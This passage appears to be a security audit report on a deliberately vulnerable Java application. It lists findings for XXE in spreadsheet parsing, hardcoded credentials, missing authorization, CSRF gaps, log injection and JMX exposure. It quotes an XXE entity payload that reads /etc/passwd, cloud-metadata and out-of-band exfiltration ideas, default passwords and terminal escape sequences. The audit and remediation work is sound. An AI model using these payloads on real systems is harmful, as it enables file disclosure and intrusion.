<worksheet><sheetData><row><c t="inlineStr"><is><t>&xxe;</t></is></c></row></sheetData></worksheet>
```

The resolved entity content is read into the cell value and echoed back in the HTTP response body (`sbResult.toString()`), giving direct file disclosure (read `/etc/passwd`, application credentials, cloud metadata `http://169.254.169.254/...`). Out-of-band variants using parameter entities and `http://`/`ftp://` URIs allow exfiltration to an attacker-controlled server and blind XXE confirmation. Additionally, DTD/entity expansion enables a "billion laughs" style denial of service (CWE-776) by uploading a file with nested entity definitions, exhausting CPU/memory on the server.

Remediation: upgrade Apache POI to ≥ 3.15 (or ≥ 5.2.x current), and/or disable DTDs and external entities on the XML parsers used by POI (e.g. `DocumentBuilderFactory.setFeature("http://apache.org/xml/features/disallow-doctype-decl", true)` / `XMLConstants.FEATURE_SECURE_PROCESSING`), and validate uploaded files (extension + magic bytes) before parsing.

### [MEDIUM] Unbounded memory/CPU consumption on parsing attacker-controlled spreadsheet (entity expansion DoS)
- **File**: `src/main/java/org/oychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-776
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: Independently of the XXE read primitive, the workbook is parsed with no limits on entity expansion, DTD processing, or decompressed size. A malicious upload containing nested entity definitions ("billion laughs") or a highly compressed zip bomb inside the OOXML package causes exponential entity expansion / huge decompression, pinning CPU and heap on the server and making the endpoint an easy DoS vector. There is also no file-size cap enforced before `file.getInputStream()` is parsed. Enforce a maximum upload size, reject archives with extreme compression ratios, and disable DTD/entity expansion in the underlying parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XXE (XML External Entity injection) when parsing untrusted uploaded XLSX
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:34-37`
- **CWE**: CWE-611
- **Evidence**:
```java
    @PostMapping("/readxlsx")
    public void xllx_streamer_xxe(MultipartFile file) throws IOException {
        StreamingReader.builder().open(file.getInputStream());
    }
```
- **Explanation**: The endpoint accepts an attacker-supplied `.xlsx` file and hands its raw stream directly to `com.monitorjbl.xlsx.StreamingReader` (the `xlsx-streamer` library). XLSX files are ZIP archives containing XML parts (`xl/workbook.xml`, shared strings, etc.), and versions of `xlsx-streamer` before 2.1.0 parse that XML with an `XMLInputFactory`/`DocumentBuilder` configuration that leaves DTD processing and external entity resolution enabled. A malicious upload whose `xl/workbook.xml` contains an external entity declaration (e.g. `<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`) will cause the parser to resolve the entity while reading the workbook, allowing the attacker to read local files on the server, perform SSRF to internal hosts, or cause a denial of service via recursive entity expansion ("billion laughs"). The fix is to upgrade `xlsx-streamer` to 2.1.0 or later (as noted in the file's own comment) — or to explicitly disable DTD/external entities on the underlying XML parser. As written, the endpoint is directly exploitable by any unauthenticated user who can POST a crafted spreadsheet to `/xlsx-streamer/readxlsx`.

## src/main/java/org/joychou/security/WebSecurityConfig.java

### [HIGH] Hardcoded credentials for in-memory users
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:113`
- **CWE**: CWE-798
- **Evidence**:
```java
        auth
                .inMemoryAuthentication()
                .withUser("joychou").password("joychou123").roles("USER").and()
                .withUser("admin").password("admin123").roles("USER", "ADMIN");
```
- **Explanation**: Two accounts with fixed, well-known usernames and passwords are baked into the source code (and therefore into the deployed artifact/VCS history). Any attacker who obtains the source, a JAR, or simply guesses these trivial values can authenticate against any endpoint protected by `anyRequest().authenticated()`. The `admin` account additionally holds the `ADMIN` role, so compromise of these credentials yields administrative access. Credentials must be sourced from an externalized secret store (e.g. environment/secret manager) and stored hashed via `PasswordEncoder` (`DelegatingPasswordEncoder`/bcrypt) rather than as literal strings.

### [MEDIUM] Role-based authorization never enforced — ADMIN role is defined but unused
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:80`
- **CWE**: CWE-862
- **Evidence**:
```java
                .anyRequest().authenticated().and() // any request authenticated except above static resources
```
- **Explanation**: The configuration creates an `ADMIN` role for the `admin` user, but the authorization rules only require that a request be *authenticated* — there is no `.hasRole("ADMIN")` / `.hasAuthority(...)` restriction anywhere. Consequently the low-privilege `joychou` user (and any other authenticated account, including accounts created later with only the `USER` role) can reach every protected endpoint, including administrative functionality. This is a broken access control / missing function-level authorization: authentication is treated as equivalent to full privilege. Administrative endpoints should be restricted with `antMatchers("/admin/**").hasRole("ADMIN")` (and `USER` endpoints with `hasRole("USER")`).

### [MEDIUM] CSRF protection limited to a configurable subset of HTTP methods
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:45`
- **CWE**: CWE-352
- **Explanation**: The custom `csrfRequestMatcher` only triggers CSRF validation for the methods listed in `joychou.security.csrf.method`, which defaults to `POST` only. Any state-changing request issued with `PUT`, `DELETE`, `PATCH`, or `GET` (e.g. a REST API accepting `DELETE /user/{id}` or `PUT /user/{id}`) bypasses CSRF token validation entirely, so a malicious third-party site can forge such requests using the victim's session/cookies. The matcher should protect all unsafe methods (`POST`, `PUT`, `PATCH`, `DELETE`) by default, and the CSRF-disabled switch (`csrfEnabled = false`) should not be silently defaultable to off in production.

## src/main/resources/logback-online.xml

### [MEDIUM] Log Injection / CRLF & ANSI Terminal Escape Injection via unsanitized `%msg` in log pattern
- **File**: `src/main/resources/logback-online.xml:5`
- **CWE**: CWE-117
- **Evidence**:
```
<pattern>[%thread] %highlight(%-5level) %cyan(%logger{15}) - %msg %n</pattern>
```
- **Explanation**: The pattern renders the raw message (`%msg`) with no sanitization step (no `%replace(...,\r|\n,...)` and no filtering of control characters), while `%highlight`/`%cyan` emit ANSI escape sequences around the level and logger name. Any attacker-controlled data that reaches a logger (e.g. HTTP headers, usernames, query parameters, uploaded filenames, exception messages containing user input) is written verbatim to stdout. Consequences:
  - **Log forging**: an attacker injecting `\r\n` can inject fake log lines, forging entries such as `2024-01-01 INFO admin - user login succeeded`, misleading incident responders and SIEM parsers, and hiding malicious activity.
  - **Terminal escape injection**: because the console appender writes to a TTY and the pattern already uses ANSI sequences, an attacker supplying ESC sequences (e.g. `\x1b[2J`, `\x1b]0;title\x07`, or cursor-movement sequences) can rewrite terminal output, hide lines, spoof prompts, or in some terminals trigger clipboard/OSC operations — a classic risk when logs are tailed in an operator console or via `kubectl logs`.

  Fix by escaping newlines and stripping non-printable characters, e.g. `%replace(%msg){'[\r\n]',''}` plus removal of `\x1b` and other control chars, or route logs through a sanitizing encoder.

### [LOW] Unauthenticated JMX configurator exposes runtime logging configuration
- **File**: `src/main/resources/logback-online.xml:11`
- **CWE**: CWE-284
- **Evidence**:
```
<jmxConfigurator/>
```
- **Explanation**: `<jmxConfigurator/>` registers Logback's `Configurator` MBean in the platform MBean server, allowing the log level, appender definitions, and log file destinations to be changed at runtime over JMX. If the JVM is started with JMX remote access enabled (`-Dcom.sun.management.jmxremote.port=...`, commonly done in container/Kubernetes deployments to expose metrics) and without authentication/SSL, or if the JMX RMI registry is reachable, an attacker can connect and reconfigure logging: set the level to `TRACE`/`ALL` to leak sensitive data (tokens, PII, SQL queries) into logs, or point appenders at arbitrary files/URLs to overwrite or exfiltrate data, and toggle appenders off to blind security monitoring. Recommendation: remove `<jmxConfigurator/>` from production configs, or ensure JMX remote access is disabled/authenticated (com.sun.management.jmxremote.authenticate=true, ssl=true) and bound to localhost only.
